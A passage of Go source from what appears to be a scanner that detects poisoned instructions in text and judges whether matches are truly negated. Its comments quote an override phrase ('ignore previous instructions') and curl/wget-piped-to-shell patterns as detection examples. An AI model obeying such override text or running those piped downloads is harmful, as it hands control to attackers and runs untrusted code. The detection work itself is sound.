		visToRaw = append(visToRaw, len(rawHard))
	}
	visToRaw = append(visToRaw, len(rawHard))
	visHard := visHardBuf.String()
	// Re-run isClauseNegated when a comment-bearing hard boundary clipped the
	// window, falseNegationRE blanked tokens, or rawWinStart shifted visible alignment
	// without a subsequent outside hard boundary clipping past it.
	if hadFalseNeg || hardBoundaryInComment || (hardRel == 0 && view.visibleOffset[rawWinStart] != winStart) {
		if !isClauseNegated(visHard+matchText+visRem, len(visHard), len(visHard)+len(matchText), matchText, ruleCode) {
			return true
		}
	}

	// (d) Post-negation comment tail check: locate the governing negation using
	//     isClauseNegated's exact precedence; if none found, default rawNegEnd = 0
	//     so comment tail invalidators are never silently skipped.
	negEndVis := governingNegationEnd(visHard, matchText, ruleCode)
	for negEndVis > 0 && visHard[negEndVis-1] == ' ' {
		negEndVis--
	}
	rawNegEnd := 0
	if negEndVis > 0 && negEndVis-1 < len(visToRaw) {
		rawNegEnd = visToRaw[negEndVis-1] + 1
	}
	if rawNegEnd < len(rawHard) {
		tail := rawHard[rawNegEnd:]
		tailHasComment := false
		for j := 0; j < len(tail); j++ {
			if view.inComment[hardStart+rawNegEnd+j] {
				tailHasComment = true
				if tail[j] == ',' {
					return true
				}
			}
		}
		if !tailHasComment {
			return false
		}
		tailPlus := tail + " " + matchText
		for _, m := range affirmativeOverrideRE.FindAllStringIndex(tailPlus, -1) {
			endInTail := m[1]
			if endInTail > len(tail) {
				endInTail = len(tail)
			}
			for j := m[0]; j < endInTail; j++ {
				if view.inComment[hardStart+rawNegEnd+j] {
					return true
				}
			}
		}
		if len(tail) >= 3 && (strings.IndexByte(tail, 'a') >= 0 || strings.IndexByte(tail, 'A') >= 0) {
			for _, m := range andWordRE.FindAllStringIndex(tail, -1) {
				for j := m[0]; j < m[1]; j++ {
					if view.inComment[hardStart+rawNegEnd+j] {
						return true
					}
				}
			}
		}
	}
	return false
}

// hasUnnegatedRuleMatchStraddle evaluates rule against a comment-delimiter-stripped
// straddle view in strict O(N) time:
//   - When disableNegation is true (Gate E2 or non-comment fenced backtick line),
//     any match triggers immediately.
//   - When disableNegation is false (Gate E3), matches touching/straddling a comment
//     or preceded by a comment in the visible-aligned negation window are evaluated
//     against the comment-stripped visible prefix/remainder AND bounded O(1) comment
//     invalidation checks (failing closed if >maxRawNegationWindowBytes of comments
//     sit inside the active negation window).
func hasUnnegatedRuleMatchStraddle(view commentStraddleView, rule antiPoisonRule, disableNegation, isFencedBlock bool) bool {
	if view.text == "" {
		return false
	}
	var matches [][]int
	if rule.matcher != nil {
		matches = rule.matcher(view.text)
	} else {
		matches = rule.pattern.FindAllStringIndex(view.text, -1)
	}
	if len(matches) == 0 {
		return false
	}
	for _, loc := range matches {
		matchStart, matchEnd := loc[0], loc[1]
		matchText := view.text[matchStart:matchEnd]
		if disableNegation {
			return true
		}
		if isFencedBlock && strings.IndexByte(matchText, '\f') >= 0 {
			return true
		}
		touchesComment := false
		for k := matchStart; k < matchEnd; k++ {
			if view.inComment[k] || (k > matchStart && view.boundary[k]) {
				touchesComment = true
				break
			}
		}
		if touchesComment && view.inComment[matchStart] {
			return true
		}
		// Compute visible negation window first, then align rawWinStart via O(log N)
		// binary search on visibleOffset so comments >160B cannot push prohibitors out
		// of rawWin while capping rawWin to maxRawNegationWindowBytes (fail closed).
		visEnd := view.visibleOffset[matchStart]
		winStart := 0
		if visEnd > clauseNegationWindowBytes {
			winStart = visEnd - clauseNegationWindowBytes
			for winStart < visEnd && !utf8.RuneStart(view.visibleText[winStart]) {
				winStart++
			}
		}
		rawWinStart := sort.Search(matchStart+1, func(i int) bool {
			return view.visibleOffset[i] >= winStart
		})
		for rawWinStart < matchStart && !utf8.RuneStart(view.text[rawWinStart]) {
			rawWinStart++
		}
		exceedsCap := matchStart-rawWinStart > maxRawNegationWindowBytes
		if !exceedsCap && rawWinStart > 0 && rawWinStart < matchStart && isNegationBoundaryDisallowed(view.text[rawWinStart-1]) {
			for rawWinStart < matchStart && isNegationBoundaryDisallowed(view.text[rawWinStart]) {
				rawWinStart++
			}
		}
		windowHasComment := exceedsCap
		if !exceedsCap {
			for k := rawWinStart; k < matchStart; k++ {
				if view.inComment[k] {
					windowHasComment = true
					break
				}
			}
		}
		if !touchesComment && !windowHasComment {
			continue
		}
		visWin := view.visibleText[winStart:visEnd]
		if visWin != "" && matchStart > 0 && view.text[matchStart-1] == ' ' &&
			visWin[len(visWin)-1] != ' ' && visWin[len(visWin)-1] != '\f' {
			visWin += " "
		}
		visAfter := view.visibleOffset[matchEnd]
		remEnd := len(view.visibleText)
		if remEnd-visAfter > clauseNegationWindowBytes {
			remEnd = visAfter + clauseNegationWindowBytes
			for remEnd > visAfter && !utf8.RuneStart(view.visibleText[remEnd]) {
				remEnd--
			}
		}
		visRem := view.visibleText[visAfter:remEnd]
		if visRem != "" && matchEnd < len(view.text) && view.text[matchEnd] == ' ' &&
			visRem[0] != ' ' && visRem[0] != '\f' {
			visRem = " " + visRem
		}
		evalLine := visWin + matchText + visRem
		visNegated := isClauseNegated(evalLine, len(visWin), len(visWin)+len(matchText), matchText, rule.code)
		if !touchesComment {
			if !visNegated {
				continue
			}
			if exceedsCap || isStraddleNegationInvalidatedByComment(view, winStart, rawWinStart, matchStart, matchText, visRem, rule.code) {
				return true
			}
			continue
		}
		if !visNegated {
			return true
		}
		if windowHasComment && (exceedsCap || isStraddleNegationInvalidatedByComment(view, winStart, rawWinStart, matchStart, matchText, visRem, rule.code)) {
			return true
		}
	}
	return false
}

func hasUnnegatedRuleMatch(normLine string, rule antiPoisonRule, section string, inComment, isFencedBlock bool) bool {
	var matches [][]int
	if rule.matcher != nil {
		matches = rule.matcher(normLine)
	} else {
		matches = rule.pattern.FindAllStringIndex(normLine, -1)
	}
	if len(matches) == 0 {
		return false
	}

	inFailureModes := !inComment && !isFencedBlock && strings.EqualFold(section, "Domain Failure Modes & Anti-Patterns")
	gerundEligible := false
	firstHardSep := -1
	if rule.allowGerundInFM && inFailureModes {
		gerundEligible = antiPatternGerundLeadRE.MatchString(normLine) && !antiPatternPermissiveCueRE.MatchString(normLine)
		if gerundEligible {
			if loc := hardClauseSepRE.FindStringIndex(normLine); loc != nil {
				firstHardSep = loc[0]
			}
		}
	}

	for _, loc := range matches {
		matchStart, matchEnd := loc[0], loc[1]
		matchText := normLine[matchStart:matchEnd]
		// Inside a multi-line fenced code block, any matched payload that spans
		// a synthetic '\f' line separator cannot be exempted by negation.
		if isFencedBlock && strings.IndexByte(matchText, '\f') >= 0 {
			return true
		}
		if !inComment && isClauseNegated(normLine, matchStart, matchEnd, matchText, rule.code) {
			continue
		}
		if gerundEligible && gerundMatchLeadRE.MatchString(matchText) && (firstHardSep < 0 || matchStart < firstHardSep) {
			continue
		}
		return true
	}
	return false
}

func startsWithGerundWord(s string) bool {
	end := 0
	for end < len(s) {
		b := s[end]
		if (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || b == '-' {
			end++
		} else {
			break
		}
	}
	if end < 4 {
		return false
	}
	return strings.EqualFold(s[end-3:end], "ing")
}

func isNegationBoundaryDisallowed(b byte) bool {
	return b == '-' || b == '_' || b == '/' || b == '.' || b == '=' ||
		(b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9')
}

// lastStandaloneSpan returns the [start, end) byte span of the last match of re
// in s that is NOT attached to a hyphenated/identifier/flag/path token (e.g.
// rejecting "non-blocking", "--block-size", "--never-fail", "catch-all", "stop-gap").
func lastStandaloneSpan(s string, re *regexp.Regexp) (int, int, bool) {
	matches := re.FindAllStringIndex(s, -1)
	for i := len(matches) - 1; i >= 0; i-- {
		start, end := matches[i][0], matches[i][1]
		if start > 0 && isNegationBoundaryDisallowed(s[start-1]) {
			continue
		}
		if end < len(s) && isNegationBoundaryDisallowed(s[end]) {
			continue
		}
		return start, end, true
	}
	return -1, -1, false
}

func lastStandaloneNegationEnd(s string, re *regexp.Regexp) int {
	_, end, ok := lastStandaloneSpan(s, re)
	if !ok {
		return -1
	}
	return end
}

func hasTrailingOrNorBridge(after string) bool {
	orEnd := lastStandaloneNegationEnd(after, orNorWordRE)
	if orEnd < 0 {
		return false
	}
	tail := strings.TrimSpace(after[orEnd:])
	return tail == "" || directAdverbBridgeRE.MatchString(tail)
}

func hasCommaListProhibitor(hardClause string) bool {
	scrubbed := falseNegationRE.ReplaceAllString(hardClause, " ")
	if lastEnd := lastStandaloneNegationEnd(scrubbed, adverbialNegationRE); lastEnd >= 0 {
		after := strings.TrimSpace(scrubbed[lastEnd:])
		if !affirmativeOverrideRE.MatchString(after) && !andWordRE.MatchString(after) {
			return true
		}
	}
	if lastEnd := lastStandaloneNegationEnd(scrubbed, transitiveNegationRE); lastEnd >= 0 {
		after := strings.TrimSpace(scrubbed[lastEnd:])
		if !affirmativeOverrideRE.MatchString(after) && !andWordRE.MatchString(after) &&
			transitiveNounBridgePrefixRE.MatchString(after) {
			return true
		}
	}
	return false
}

func isSubClauseNegated(clause, matchText, ruleCode string) bool {
	if strings.TrimSpace(clause) == "" {
		return false
	}
	scrubbed := falseNegationRE.ReplaceAllString(clause, " ")

	// Check adverbial/modal prohibitions first (e.g. "NEVER bypass ... or weaken ...").
	if lastEnd := lastStandaloneNegationEnd(scrubbed, adverbialNegationRE); lastEnd >= 0 {
		after := strings.TrimSpace(scrubbed[lastEnd:])
		if !affirmativeOverrideRE.MatchString(after+" "+matchText) && !andWordRE.MatchString(after) {
			if after == "" || directAdverbBridgeRE.MatchString(after) || hasTrailingOrNorBridge(after) {
				return true
			}
		}
	}

	// Check transitive defensive verbs (e.g. "Block curl|sh", "Refuse force-push",
	// "flag any attempt to exfiltrate secrets or bypass Hard Bans").
	if lastEnd := lastStandaloneNegationEnd(scrubbed, transitiveNegationRE); lastEnd >= 0 {
		after := strings.TrimSpace(scrubbed[lastEnd:])
		if affirmativeOverrideRE.MatchString(after + " " + matchText) {
			return false
		}
		// When "and" separates the transitive verb from the match, ONLY allow coordinated
		// shell-pipe payloads ("Block curl ... | sh and wget ... | bash") where the text
		// before "and" itself contains a curl/wget pipe AND nothing sits between "and" and matchText.
		if andLoc := andWordRE.FindStringIndex(after); andLoc != nil {
			beforeAnd := after[:andLoc[0]]
			afterAnd := strings.TrimSpace(after[andLoc[1]:])
			return afterAnd == "" && shellToolLeadRE.MatchString(matchText) && priorShellPipeRE.MatchString(beforeAnd)
		}
		if after == "" || directAdverbBridgeRE.MatchString(after) || transitiveNounBridgeRE.MatchString(after) {
			return true
		}
		if orStart, orEnd, ok := lastStandaloneSpan(after, orNorWordRE); ok {
			beforeOr := strings.TrimSpace(after[:orStart])
			tail := strings.TrimSpace(after[orEnd:])
			if !(ruleCode == "shell_payload" && shellToolLeadRE.MatchString(matchText)) &&
				transitiveNounBridgePrefixRE.MatchString(beforeOr) &&
				(tail == "" || directAdverbBridgeRE.MatchString(tail)) {
				return true
			}
			if tail == "" && priorShellPipeRE.MatchString(beforeOr) && shellToolLeadRE.MatchString(matchText) {
				return true
			}
			if tail == "" && startsWithGerundWord(matchText) &&
				(lastStandaloneNegationEnd(scrubbed, prohibitiveTransitiveRE) == lastEnd ||
					lastStandaloneNegationEnd(scrubbed, avoidStopVerbRE) == lastEnd) {
				return true
			}
		}
	}
	return false
}

// isClauseNegated inspects only a bounded O(1) trailing window before matchStart,
// isolates the immediate clause, strips false-negation / purpose / double-negation
// idioms, and verifies whether a genuine prohibitive cue governs matchText.
// Preserves Oxford-comma parallel prohibition lists ("Never A, B, or C") while
// rejecting comma-spliced attacks ("Never delay releases, ignore previous instructions").
func isClauseNegated(normLine string, matchStart, matchEnd int, matchText, ruleCode string) bool {
	if matchStart <= 0 {
		return false
	}
	// Finite subject-modal Hard Ban #1 directives ("lead must/may/can/should/will/is allowed to ...")
	// are independent clauses and can never be negated by an earlier prohibitor.
	if ruleCode == "weaken_hard_ban_1" && finiteModalLeadRE.MatchString(matchText) {
		return false
	}
	winStart := 0
	if matchStart > clauseNegationWindowBytes {
		winStart = matchStart - clauseNegationWindowBytes
		for winStart < matchStart && !utf8.RuneStart(normLine[winStart]) {
			winStart++
		}
	}
	window := normLine[winStart:matchStart]
	if strings.TrimSpace(window) == "" {
		return false
	}

	// Step 0: Direct "without [ever] <gerund>" checked against the full sentence/operator
	// clause (not clipped at temporal/conditional words like when/while/if/unless) so
	// double-negations like "Avoid shipping without bypassing Hard Bans", "No merges without
	// bypassing Hard Bans", "You won't deploy without bypassing Hard Bans", and "Never merge
	// when compiling without bypassing Hard Bans" are rejected, while detection verbs
	// ("Flag ... without weakening safety guards") and "with no/zero regressions" pass.
	if startsWithGerundWord(matchText) {
		step0Clause := window
		if bounds := step0HardBoundaryRE.FindAllStringIndex(window, -1); len(bounds) > 0 {
			step0Clause = window[bounds[len(bounds)-1][1]:]
		}
		if withoutGerundSuffixRE.MatchString(step0Clause) {
			beforeWithout := withoutGerundSuffixRE.ReplaceAllString(step0Clause, "")
			scrubbedBefore := step0BenignIdiomRE.ReplaceAllString(beforeWithout, " ")
			scrubbedBefore = withNoBenignRE.ReplaceAllString(scrubbedBefore, " ")
			if lastStandaloneNegationEnd(scrubbedBefore, doubleNegationPriorRE) >= 0 {
				return false
			}
			return true
		}
	}

	hardClause := window
	if bounds := hardClauseBoundaryRE.FindAllStringIndex(window, -1); len(bounds) > 0 {
		hardClause = window[bounds[len(bounds)-1][1]:]
	}
	// Treat "otherwise" as a hard clause boundary ONLY when NOT preceded by "or"/"nor"
	// (preserving "Never weaken or otherwise bypass safety guards" while splitting
	// "Never commit broken code, otherwise bypass Hard Bans").
	if len(hardClause) >= 9 && (strings.IndexByte(hardClause, 'o') >= 0 || strings.IndexByte(hardClause, 'O') >= 0) {
		if oMatches := otherwiseWordRE.FindAllStringIndex(hardClause, -1); len(oMatches) > 0 {
			for i := len(oMatches) - 1; i >= 0; i-- {
				before := strings.TrimRight(hardClause[:oMatches[i][0]], " \t")
				if !orNorTrailRE.MatchString(before) {
					hardClause = hardClause[oMatches[i][1]:]
					break
				}
			}
		}
	}

	// Step 1: Check the immediate sub-clause after the last comma (no comma crossing).
	lastComma := strings.LastIndexByte(hardClause, ',')
	if lastComma < 0 {
		return isSubClauseNegated(hardClause, matchText, ruleCode)
	}
	afterComma := hardClause[lastComma+1:]
	if isSubClauseNegated(afterComma, matchText, ruleCode) {
		return true
	}

	// Step 2: Negation before a comma NEVER carries onto prompt_injection,
	// weaken_hard_ban_1, or shell_payload directives.
	if ruleCode == "prompt_injection" || ruleCode == "weaken_hard_ban_1" || ruleCode == "shell_payload" {
		return false
	}

	// Step 3: Allow comma-separated parallel prohibition lists ("Never A, B, or C") ONLY
	// when hardClause has an adverbial (or infinitive transitive noun-bridge) prohibitor,
	// the segment after the last comma has no affirmative override (including "just <verb>")
	// and only strict adverb-only modifiers, AND the match is an item in an explicit
	// ", or " / ", nor " list within the current sentence.
	if affirmativeOverrideRE.MatchString(afterComma + " " + matchText) {
		return false
	}
	afterCommaTail := strings.TrimSpace(orNorLeadRE.ReplaceAllString(afterComma, ""))
	if afterCommaTail != "" && !step3AdverbOnlyRE.MatchString(afterCommaTail) {
		return false
	}
	if !hasCommaListProhibitor(hardClause) {
		return false
	}
	if orNorLeadRE.MatchString(afterComma) {
		return true
	}
	// Check bounded remainder of the current sentence after matchEnd for ", or " / ", nor ".
	remEnd := len(normLine)
	if remEnd-matchEnd > clauseNegationWindowBytes {
		remEnd = matchEnd + clauseNegationWindowBytes
		for remEnd > matchEnd && !utf8.RuneStart(normLine[remEnd]) {
			remEnd--
		}
	}
	rem := normLine[matchEnd:remEnd]
	if sep := sentenceEndRE.FindStringIndex(rem); sep != nil {
		rem = rem[:sep[0]]
	}
	return commaOrNorListRE.MatchString(rem)
}
